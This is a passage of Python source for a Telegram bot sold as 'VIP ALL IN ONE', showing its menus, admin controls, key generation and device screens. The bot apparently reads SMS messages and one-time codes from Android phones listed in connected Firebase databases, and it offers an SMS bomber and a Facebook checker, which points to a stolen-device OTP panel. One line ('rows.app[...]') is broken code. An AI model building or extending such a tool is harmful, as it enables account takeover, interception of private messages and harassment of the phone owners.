                    access_msg, parse_mode="HTML", reply_markup=kb)
            except Exception:
                pass
        return False

    return True


# ============================================================
# FORCE VERIFY CALLBACK
# ============================================================
async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"

    if maintenance_mode and uid not in ADMIN_IDS:
        try:
            await q.edit_message_caption(
                caption=_bold_blockquote(f"{pe('warn')} <b>MAINTENANCE MODE ON</b>"),
                parse_mode="HTML")
        except Exception:
            pass
        return

    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined

    if joined:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        context.user_data.pop("force_join_verified", None)
        try:
            await q.answer("✅ All channels joined!")
        except Exception:
            pass
        try:
            await q.message.delete()
        except Exception:
            pass
        if captcha_enabled and uid not in ADMIN_IDS:
            question, answer = _new_math_captcha()
            context.user_data["force_join_captcha"] = answer
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=_bold_blockquote(
                    f"{pe('lock')} <b>VERIFY CAPTCHA</b>\n\n"
                    f"Solve: {question} = ?"),
                parse_mode="HTML")
        else:
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        verified_access_users.discard(uid)
        context.user_data.pop("force_join_captcha", None)
        try:
            await ensure_all_force_join_links(context.bot)
        except Exception as exc:
            logger.warning("force_verify ensure links: %s", exc)
        try:
            await q.answer("❌ Join / Request all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(list(REQUIRED_CHANNELS))
        try:
            await q.message.delete()
        except Exception:
            pass
        await send_welcome_photo(
            chat_id=q.message.chat_id, first_name=first_name,
            user_id=uid, show_force_join=True,
            reply_markup=kb, bot=context.bot)


# ============================================================
# MAIN MENU
# ============================================================
def connect_inline_kb(user_id: int = 0):
    """Main hub — always plain buttons so /start is reliable."""
    return plain_main_kb(user_id)


def main_home_kb(user_id: int = 0):
    return plain_main_kb(user_id)


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    """Send welcome with multi-level fallback so /start never dies on emoji/API issues.

    Prefer plain unicode caption first (most reliable). Rich <tg-emoji> is optional.
    """
    rich_caption = build_welcome_caption_joined(first_name, uid)
    plain_caption = plain_welcome_caption(first_name, uid)
    kb = plain_main_kb(uid)

    # 1) Photo + plain caption (most reliable)
    try:
        await context.bot.send_photo(
            chat_id=chat_id,
            photo=WELCOME_IMAGE_URL,
            caption=plain_caption,
            parse_mode="HTML",
            reply_markup=kb,
        )
        return
    except Exception as exc:
        logger.warning("welcome photo+plain failed: %s", exc)

    # 2) Photo + rich caption (premium emoji)
    try:
        await context.bot.send_photo(
            chat_id=chat_id,
            photo=WELCOME_IMAGE_URL,
            caption=rich_caption,
            parse_mode="HTML",
            reply_markup=kb,
        )
        return
    except Exception as exc:
        logger.warning("welcome photo+rich failed: %s", exc)

    # 3) Text + plain
    try:
        await context.bot.send_message(
            chat_id=chat_id,
            text=plain_caption,
            parse_mode="HTML",
            reply_markup=kb,
        )
        return
    except Exception as exc:
        logger.warning("welcome text+plain failed: %s", exc)

    # 4) Text + rich
    try:
        await context.bot.send_message(
            chat_id=chat_id,
            text=rich_caption,
            parse_mode="HTML",
            reply_markup=kb,
        )
        return
    except Exception as exc:
        logger.error("welcome text+rich failed: %s", exc)

    # 5) Absolute last resort
    try:
        await context.bot.send_message(
            chat_id=chat_id,
            text="VIP ALL IN ONE BOT\n\nSend /start again or contact admin.",
            reply_markup=kb,
        )
    except Exception as exc2:
        logger.error("welcome ultimate fallback failed: %s", exc2)


# ============================================================
# STYLING HELPERS
# ============================================================
def make_blockquote(text: str) -> str:
    if not text:
        return text
    stripped = text.strip()
    if stripped.startswith("<blockquote>") or stripped.startswith(">"):
        return text
    return f"<blockquote>{text}</blockquote>"


def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)

    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)

    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)"
        r'|(?P<tg_emoji><tg-emoji\s+emoji-id="(?P<eid>\d+)">(?P<efb>.*?)</tg-emoji>)'
        r"|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            inner = match.group("html_inner")
            pieces.append(f"<code>{html_escape(inner, quote=False)}</code>")
        elif match.group("tg_emoji"):
            # Preserve premium custom emoji tags as-is
            pieces.append(
                f'<tg-emoji emoji-id="{match.group("eid")}">{match.group("efb")}</tg-emoji>'
            )
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = None,
                  icon: str = None, icon_custom_emoji_id: str = None):
    """Luxurious inline button — unicode icon + clean label (no custom emoji id)."""
    label = (text or "").strip()
    label = re.sub(
        r"^[\s\U0001F300-\U0001FAFF\u2600-\u27BF\uFE0F\u200D]+",
        "",
        label,
    ).strip()
    for fb in list(PE_FALLBACK.values()):
        if fb and label.startswith(fb):
            label = label[len(fb):].strip()
    # Luxury glyph set (stable everywhere)
    LUX = {
        "search": "◈", "diamond": "◆", "rocket": "▴", "gift": "◇",
        "fire": "◉", "star": "★", "tada": "✦", "online": "●",
        "key": "⚑", "mail": "✉", "crown": "♛", "announce": "◈",
        "chart": "▣", "back": "‹", "home": "⌂", "check": "✓",
        "cross": "✕", "warn": "⚠", "alert": "▸", "zap": "⚡",
        "hourglass": "…", "pin": "▣", "shield": "⬡", "party": "✦",
        "plane": "➤", "lock": "⬡", "unlock": "◇", "refresh": "↻",
        "trash": "✕", "reply": "↩", "view": "◎", "cancel": "✕",
        "vote": "★", "end": "■", "gen": "◉", "folder": "▤",
        "free": "✧", "bell": "◉", "cool": "◆", "heartfire": "♡",
        "red": "●", "flag": "⚑",
    }
    glyph = ""
    if icon:
        glyph = LUX.get(icon) or PE_FALLBACK.get(icon, "")
    if glyph:
        label = f"{glyph}  {label}"
    kwargs = {}
    # Bot API button style when library supports it
    if style in ("primary", "success", "danger"):
        try:
            return InlineKeyboardButton(label, callback_data=callback_data, style=style)
        except TypeError:
            pass
        try:
            return InlineKeyboardButton(
                label, callback_data=callback_data, api_kwargs={"style": style},
            )
        except TypeError:
            pass
    return InlineKeyboardButton(label, callback_data=callback_data)


def _strip_custom_emoji_markup(reply_markup):
    """Clone markup without icon_custom_emoji_id (legacy safety)."""
    if reply_markup is None:
        return None
    try:
        rows_out = []
        keyboard = getattr(reply_markup, "inline_keyboard", None) or []
        for row in keyboard:
            new_row = []
            for btn in row:
                t = getattr(btn, "text", None) or ""
                cb = getattr(btn, "callback_data", None)
                url = getattr(btn, "url", None)
                if url:
                    new_row.append(InlineKeyboardButton(t, url=url))
                elif cb is not None:
                    new_row.append(InlineKeyboardButton(t, callback_data=cb))
                else:
                    new_row.append(InlineKeyboardButton(t))
            rows_out.append(new_row)
        return InlineKeyboardMarkup(rows_out)
    except Exception:
        return reply_markup



def plain_main_kb(user_id: int = 0):
    """Main menu — luxury 2-col grid."""
    rows = [
        [
            styled_button("FB CHECKER", "mode_checker", icon="search", style="primary"),
            styled_button("OTP PANEL", "mode_otp", icon="diamond", style="primary"),
        ],
        [
            styled_button("BOT HOSTING", "mode_hosting", icon="rocket", style="primary"),
            styled_button("FILE SHARE", "mode_files", icon="gift", style="primary"),
        ],
        [
            styled_button("SMS BOMBER", "mode_bomber", icon="fire", style="danger"),
            styled_button("VIP STORE", "mode_store", icon="star", style="success"),
        ],
        [
            styled_button("GIVEAWAY", "mode_vote", icon="tada", style="success"),
            styled_button("GENERATE", "generate_number", icon="online", style="primary"),
        ],
        [
            styled_button("REDEEM KEY", "redeem_help", icon="key", style="success"),
            styled_button("SUPPORT", "raise_ticket", icon="mail", style="primary"),
        ],
    ]
    if user_id in ADMIN_IDS:
        rows.append([styled_button("ADMIN CONTROL", "admin_back", icon="crown", style="danger")])
        rows.append([
            styled_button("TICKETS", "admin_tickets", icon="announce", style="primary"),
            styled_button("STORE ADMIN", "store_admin", icon="chart", style="primary"),
        ])
    return InlineKeyboardMarkup(rows)


def plain_welcome_caption(first_name: str, user_id: int) -> str:
    """Premium welcome — custom emoji only."""
    safe_name = html_escape((first_name or "User").strip())
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
    remaining = "UNLIMITED" if user_id in ADMIN_IDS else str(format_remaining_time(user_id))
    rec = _ensure_user_record(user_id)
    ref_count = rec.get("referral_count", 0)
    return (
        f"{pe('crown')} <b>𝐕𝐈𝐏 𝐀𝐋𝐋 𝐈𝐍 𝐎𝐍𝐄 𝐁𝐎𝐓</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n\n"
        f"{pe('party')} <b>𝐖𝐄𝐋𝐂𝐎𝐌𝐄,</b> {safe_name}\n\n"
        f"❝ 𝐖𝐇𝐄𝐑𝐄 𝐓𝐄𝐂𝐇𝐍𝐎𝐋𝐎𝐆𝐘 𝐌𝐄𝐄𝐓𝐒 𝐑𝐎𝐘𝐀𝐋𝐓𝐘. {pe('crown')} ❞\n\n"
        f"{pe('diamond')} <b>𝐘𝐎𝐔𝐑 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐅𝐄𝐀𝐓𝐔𝐑𝐄𝐒</b>\n\n"
        f"{pe('search')} 𝐅𝐁 𝐂𝐇𝐄𝐂𝐊𝐄𝐑\n"
        f"{pe('diamond')} 𝐎𝐓𝐏 𝐏𝐀𝐍𝐄𝐋\n"
        f"{pe('rocket')} 𝐁𝐎𝐓 𝐇𝐎𝐒𝐓𝐈𝐍𝐆\n"
        f"{pe('gift')} 𝐅𝐈𝐋𝐄 𝐒𝐇𝐀𝐑𝐈𝐍𝐆\n"
        f"{pe('fire')} 𝐒𝐌𝐒 𝐁𝐎𝐌𝐁𝐄𝐑\n"
        f"{pe('star')} 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐒𝐓𝐎𝐑𝐄\n"
        f"{pe('tada')} 𝐕𝐎𝐓𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('crown')} <b>𝐀𝐂𝐂𝐎𝐔𝐍𝐓 𝐒𝐓𝐀𝐓𝐔𝐒</b>\n\n"
        f"{pe('online')} 𝐀𝐜𝐜𝐞𝐬𝐬 : <b>{html_escape(remaining)}</b>\n"
        f"{pe('chart')} 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥𝐬 : <b>{ref_count}</b>\n"
        f"{pe('gift')} 𝐑𝐞𝐰𝐚𝐫𝐝 : <b>+{REFERRAL_HOURS}h + ₹{REFERRAL_WALLET_RUPEES:.0f} wallet / invite</b>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('announce')} <b>𝐑𝐄𝐅𝐄𝐑 &amp; 𝐄𝐀𝐑𝐍</b>\n\n"
        f"{pe('plane')} Invite friends · unlock free access\n"
        f"{pe('key')} Link:\n<code>{html_escape(refer_link)}</code>\n\n"
        f"{pe('shield')} <b>VIP ALL IN ONE</b>"
    )



def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r'\d+', s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb(viewer_id: int = 0):
    maintenance_label = "TURN BOT ON" if maintenance_mode else "TURN BOT OFF"
    captcha_label = "CAPTCHA ON" if captcha_enabled else "CAPTCHA OFF"
    rows = [
        [styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap")],
        [styled_button("MANAGE FIREBASES", "admin_manage_fb", "primary", icon="eyes")],
        [styled_button("BOT STATISTICS", "admin_stats", "primary", icon="chart")],
        [styled_button("GENERATE KEY", "admin_genkey", "success", icon="key")],
        [styled_button("LIST KEYS", "admin_listkeys", "primary", icon="unlock")],
        [styled_button("GIFT ACCESS", "admin_gift_access", "success", icon="tada")],
        [styled_button("BROADCAST", "admin_broadcast", "success", icon="announce")],
        [styled_button("BAN USER", "admin_ban_user", "danger", icon="alert")],
        [styled_button("UNBAN USER", "admin_unban_user", "success", icon="check")],
        [styled_button("BANNED LIST", "admin_banned_list", "primary", icon="red")],
        [styled_button("HOST PENDING", "host_pending", "success", icon="hourglass")],
        [styled_button("HOST BAN", "host_ban_user", "danger", icon="alert")],
        [styled_button("HOST UNBAN", "host_unban_user", "success", icon="check")],
        [styled_button("APPROVE BOMBER", "admin_bomber_approve", "success", icon="rocket")],
        [styled_button("REVOKE BOMBER", "admin_bomber_revoke", "danger", icon="alert")],
        [styled_button("BOMBER USERS", "admin_bomber_list", "primary", icon="fire")],
        [styled_button("GEN BOMBER KEY", "admin_bomber_genkey", "success", icon="key")],
        [styled_button("LIST BOMBER KEYS", "admin_bomber_listkeys", "primary", icon="unlock")],
        [styled_button(maintenance_label, "admin_toggle_maintenance", "danger",
                        icon="online" if maintenance_mode else "red")],
        [styled_button("FEATURE MAINTENANCE", "admin_feature_maint", "primary", icon="warn")],
        [styled_button(captcha_label, "admin_toggle_captcha", "primary", icon="lock")],
        [styled_button("ADD FORCE JOIN CHANNEL", "admin_add_channel", "success", icon="star")],
        [styled_button("FORCE JOIN CHANNELS", "admin_channels", "primary", icon="eyes")],
        [styled_button("SUPPORT TICKETS", "admin_tickets", "primary", icon="announce")],
    ]
    if is_owner(viewer_id):
        rows.append([styled_button("ADD ADMIN", "admin_add_admin", "success", icon="crown")])
        rows.append([styled_button("REMOVE ADMIN", "admin_remove_admin", "danger", icon="alert")])
        rows.append([styled_button("ADMIN LIST", "admin_list_admins", "primary", icon="crown")])
    rows.append([styled_button("MAIN MENU", "main_home", icon="back")])
    return InlineKeyboardMarkup(rows)


def admin_feature_maint_kb():
    """Toggle individual features under maintenance."""
    rows = []
    for key in FEATURE_MAINT_KEYS:
        on = bool(feature_maintenance.get(key, False))
        label = FEATURE_MAINT_LABELS.get(key, key)
        status = "OFF · Maintenance" if on else "ON · Live"
        rows.append([
            styled_button(
                f"{label}: {status}",
                f"admin_toggle_feat:{key}",
                "danger" if on else "success",
                icon="red" if on else "online",
            )
        ])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def _feature_maint_status_text() -> str:
    lines = [
        f"{pe('warn')} <b>Feature Maintenance</b>\n",
        "Toggle each module independently.\n",
        f"{pe('red')} OFF = users see maintenance\n",
        f"{pe('online')} ON = feature is live\n",
    ]
    if maintenance_mode:
        lines.append(f"{pe('alert')} <b>Global bot maintenance is ON</b> — all modules locked.\n")
    lines.append("Tap a button to toggle:")
    return "\n".join(lines)


def admin_gift_kb():
    return InlineKeyboardMarkup([
        [styled_button("GIFT SINGLE USER", "admin_gift_single", "primary", icon="gift")],
        [styled_button("GIFT ALL USERS", "admin_gift_all", "success", icon="tada")],
        [styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")],
    ])


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([styled_button(str(tag), f"admin_fb_info:{i}", "primary", icon="fire")])
            rows.append([
                styled_button("REFRESH", f"admin_fb_refresh:{i}", "success", icon="zap"),
                styled_button("DELETE", f"admin_fb_delete:{i}", "danger", icon="cross"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("ADD FIREBASE", "admin_add_firebase", "success", icon="zap")])
    rows.append([styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")])
    return InlineKeyboardMarkup(rows)


def admin_back_kb():
    return InlineKeyboardMarkup([
        [styled_button("ADMIN PANEL", "admin_back", "danger", icon="back")]])


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append([styled_button(
            f"🗑 REMOVE {channel.get('label', channel.get('id', '?'))[:35]}",
            f"admin_remove_channel:{index}", "danger")])
    rows.append([styled_button("➕ ADD CHANNEL", "admin_add_channel", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "primary")])
    return InlineKeyboardMarkup(rows)


DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = f"🟢 {cid}"
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success")])
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "scan_active", "primary")])
    rows.append([styled_button("🔙 BACK", "menu_back", "danger")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("LAST 5 SMS", f"sms:{device_id}", "primary", icon="announce")],
        [styled_button("GENERATE AGAIN", "generate_number", "success", icon="online")],
        [styled_button("MAIN MENU", "main_home", "primary", icon="back")],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("REFRESH SMS", f"sms_refresh:{device_id}", "primary", icon="refresh")],
        [styled_button("GENERATE AGAIN", "generate_number", "success", icon="online")],
        [styled_button("STOP OTP + MAIN MENU", "smsmon_stop_all", "danger", icon="cross")],
        [styled_button("MAIN MENU", "main_home", "primary", icon="back")],
    ])


def sms_monitor_kb(device_id: str):
    return InlineKeyboardMarkup([
        [styled_button("STOP OTP MONITOR", f"smsmon_stop:{device_id}", "danger", icon="cross")],
        [styled_button("STOP + MAIN MENU", "smsmon_stop_all", "danger", icon="cross")],
        [styled_button("MAIN MENU", "main_home", "primary", icon="back")],
    ])


def manage_fb_kb(uid: int):
    """User manage Firebase — view/delete only (no add). Admin adds global FBs."""
    sess = user_sessions.get(uid, {})
    fb_list = sess.get("fb_list", [])
    rows = []
    for i, (url, tag) in enumerate(fb_list):
        short = fb_host_short(url)
        rows.append([styled_button(f"{tag} — {short}", f"fbnoop:{i}", "primary")])
        rows.append([
            styled_button("👁 VIEW", f"scan_fb:{i}", "success"),
            styled_button("🗑 DELETE", f"delete_fb:{i}", "danger"),
        ])
    if not fb_list:
        rows.app[styled_button("No Firebase connected", "noop", icon="warn")]
    rows.append([InlineKeyboardButton("MAIN MENU", callback_data="main_home")])
    return InlineKeyboardMarkup(rows)


def firebase_connected_kb(uid: int):
    # Users no longer manage Firebase — only generate / scan via global panels
    return InlineKeyboardMarkup([
        [styled_button("📞 CHOOSE NUMBER", "generate_number", "success")],
        [styled_button("🔍 NUMBER FINDER", "number_finder", "primary")],
        [InlineKeyboardButton("MAIN MENU", callback_data="main_home")],
    ])


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _seconds_until_next_refresh() -> int:
    elapsed = time.monotonic() - _last_refresh_time
    remaining = ADMIN_DEVICE_REFRESH_INTERVAL - elapsed
    return max(0, int(remaining))


def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return ("📋 *Manage Firebases*\n\n"
                "Abhi koi Firebase add nahi hai.\n"
                "➕ ADD FIREBASE se URL add karo.")
    lines = ["📋 *Manage Firebases*\n"]
    per_fb = global_device_cache.get("per_fb", {}) or {}
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        lines.append(f"*{tag}*\n   🟢 {online}  |  🔴 {offline}  |  📊 {online + offline}")
    lines.append(f"\nTotal panels: {len(global_fb_list)}/{MAX_FIREBASES}")
    lines.append(f"Cache: `{global_device_cache.get('updated_at') or 'not loaded'}`")
    remaining = _seconds_until_next_refresh()
    mins, secs = divmod(remaining, 60)
    lines.append(f"\n⏳ Next auto-refresh in: *{mins}:{secs:02d}*")
    lines.append("🔄 REFRESH se abhi update karo.")
    return "\n".join(lines)


async def _admin_panel_live_loop(bot, uid: int, chat_id: int, message_id: int):
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(
                    chat_id=chat_id, message_id=message_id, text=text,
                    parse_mode="Markdown", reply_markup=admin_firebases_kb())
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if "message to edit not found" in msg or "message can't be edited" in msg:
                    break
                logger.info("admin panel live edit failed: %s", exc)
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        logger.error("admin panel live loop crashed: %s", exc)
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(bot, uid: int, chat_id: int, message_id: int):
    _stop_admin_panel_live_task(uid)
    task = asyncio.create_task(_admin_panel_live_loop(bot, uid, chat_id, message_id))
    admin_panel_live_tasks[uid] = task


# ============================================================
# SESSION
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {"fb_list": [], "active_fb_idx": 0, "devices": {},
                "current_device": "", "mode": "online",
                "awaiting_fb_add": False, "device_page": 0}
        user_sessions[uid] = sess
    return sess


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    online_count = sess.get("online_count", 0)
    offline_count = sess.get("offline_count", 0)
    total_count = sess.get("total_count", online_count + offline_count)
    await q.edit_message_text(
        f"📞 *DEVICES INFO*\n\n"
        f"🟢 ONLINE : {online_count}\n"
        f"🔴 OFFLINE : {offline_count}\n"
        f"📊 TOTAL : {total_count}\n"
        f"🔗 Firebase: {len(sess.get('fb_list', []))}\n\n"
        "Tap a device below.",
        parse_mode="Markdown",
        reply_markup=device_list_kb(devices, mode="online", page=page))


# ============================================================
# DEVICE VIEW BUILDER (reusable)
# ============================================================
def _build_device_view(device_id: str, info: dict):
    """Return (text, reply_markup, mode) for a device info screen."""
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    raw = info.get("raw") or {}
    phone = info.get("phone") or "N/A"
    online = bool(info.get("online"))
    network = raw.get("network") or raw.get("operator") or "—"
    android = raw.get("android") or raw.get("androidVersion") or raw.get("os") or "—"
    battery = raw.get("battery") or raw.get("batteryLevel") or "—"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    text = (f"📱 *{real_cid}*\n\n"
            f"🌐 Firebase: `{tag}`\n"
            f"🆔 ID: `{real_cid}`\n"
            f"📡 Status: {'🟢 ONLINE' if online else '🔴 OFFLINE'}\n"
            f"📞 Phone: `{phone}`\n"
            f"📶 Network: {network}\n"
            f"🤖 Android: {android}\n"
            f"🔋 Battery: {battery}")
    mode = "online" if online else "offline"
    return text, device_actions_kb(device_id, mode), mode


async def _show_device_view(q, sess, device_id: str):
    """Show device info screen, with fallback rebuild if info is missing."""
    info = sess.get("devices", {}).get(device_id)
    if not info:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if fb_url:
            info = {
                "fb_url": fb_url,
                "fb_tag": parsed_tag,
                "real_cid": parsed_cid,
                "phone": "",
                "online": True,
                "raw": {},
            }
            sess.setdefault("devices", {})[device_id] = info
        else:
            await _safe_edit_callback_message(
                q,
                "❌ *Device not found.*\n\nPlease tap REFRESH.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("REFRESH", callback_data="scan_active")],
                    [InlineKeyboardButton("BACK", callback_data="menu_back")],
                ]))
            return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                       reply_markup=markup)
    return True


# ============================================================
# /start
# ============================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    first_name = update.effective_user.first_name or "User"
    username = update.effective_user.username or str(uid)

    if is_banned(uid) and uid not in ADMIN_IDS:
        msg = update.effective_message
        if msg:
            await msg.reply_text(
                _bold_blockquote(
                    "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                    "⛔ 𝗔𝗽𝗻𝗮 𝗮𝗰𝗰𝗲𝘀𝘀 𝗯𝗮𝗻 𝗵𝗼 𝗰𝗵𝘂𝗸𝗮 𝗵𝗮𝗶.\n"
                    "Owner / Admin se contact karo."),
                parse_mode="HTML",
            )
        return

    if uid not in known_users:
        known_users.add(uid)
        _save_user_ids()

    _ensure_user_record(uid)
    context.user_data.pop("force_join_captcha", None)
    context.user_data.pop("force_join_verified", None)

    payload = ""
    if update.message and update.message.text and " " in update.message.text:
        parts = update.message.text.split(maxsplit=1)
        if len(parts) > 1:
            payload = parts[1].strip()

    # --- File share deep link (FREE — no OTP access required) ---
    if payload.startswith("file_"):
        token = payload[5:].strip()
        info = get_shared_file(token)
        if not info:
            await update.message.reply_text(
                "❌ File not found or link expired.",
                reply_markup=main_home_kb(uid),
            )
            return
        try:
            await context.bot.send_document(
                chat_id=update.effective_chat.id,
                document=info["file_id"],
                caption=(
                    f"📁 <b>{html_escape(info.get('file_name') or 'file')}</b>\n"
                    f"⬇️ Downloads: <code>{int(info.get('downloads') or 0) + 1}</code>\n\n"
                    f"🛡️ VIP ALL IN ONE"
                ),
                parse_mode="HTML",
            )
            bump_file_download(token)
        except Exception as exc:
            logger.error("file share send failed: %s", exc)
            await update.message.reply_text(
                "❌ Could not send file (may be deleted from Telegram).",
                reply_markup=main_home_kb(uid),
            )
        return

    # --- Referral ---
    if payload.startswith("ref_"):
        try:
            referrer_id = int(payload[4:])
            result = await process_referral(referrer_id, uid)
            if result["success"]:
                try:
                    ref_msg = _bold_blockquote(
                        "🎉 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗦𝗨𝗖𝗖𝗘𝗦𝗦\n\n"
                        f"👤 @{username} 𝗝𝗢𝗜𝗡𝗘𝗗 𝗨𝗦𝗜𝗡𝗚 𝗬𝗢𝗨𝗥 𝗟𝗜𝗡𝗞\n\n"
                        f"⏳ +{REFERRAL_HOURS}h ACCESS + ₹{REFERRAL_WALLET_RUPEES:.0f} WALLET\n"
                        f"📊 𝗔𝗖𝗖𝗘𝗦𝗦 : {result.get('referrer_remaining', 'N/A')}")
                    await context.bot.send_message(
                        chat_id=referrer_id, text=ref_msg, parse_mode="HTML")
                except Exception as exc:
                    logger.exception(
                        f"[REFERRAL] notification failed: referrer={referrer_id}, err={exc}")
        except (ValueError, TypeError):
            pass

    # Explicit force-join gate (private + public) before anything else
    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        try:
            joined_ok = await check_force_join(context.bot, uid)
        except Exception as exc:
            logger.error("start force-join check crashed: %s", exc)
            joined_ok = False
        if not joined_ok:
            user_access_state[uid] = False
            verified_access_users.discard(uid)
            context.user_data.pop("force_join_captcha", None)
            context.user_data.pop("force_join_verified", None)
            # Auto-create missing private invite links, then show ALL channels
            try:
                await ensure_all_force_join_links(context.bot)
            except Exception as exc:
                logger.warning("ensure links on start failed: %s", exc)
            # Show every required channel (name + link), not only unjoined
            kb = build_dynamic_force_join_keyboard(list(REQUIRED_CHANNELS))
            caption = build_forcejoin_caption(first_name)
            wrapped = _bold_blockquote(caption)
            chat_id = update.effective_chat.id
            sent_ok = False
            try:
                await context.bot.send_photo(
                    chat_id=chat_id,
                    photo=WELCOME_IMAGE_URL,
                    caption=wrapped,
                    parse_mode="HTML",
                    reply_markup=kb,
                )
                sent_ok = True
            except Exception as exc:
                logger.warning("start force-join photo failed: %s", exc)
            if not sent_ok:
                try:
                    await context.bot.send_message(
                        chat_id=chat_id, text=wrapped, parse_mode="HTML",
                        reply_markup=kb, disable_web_page_preview=True)
                    sent_ok = True
                except Exception as exc:
                    logger.error("start force-join text failed: %s", exc)
            if not sent_ok:
                try:
                    await context.bot.send_message(
                        chat_id=chat_id,
                        text=(
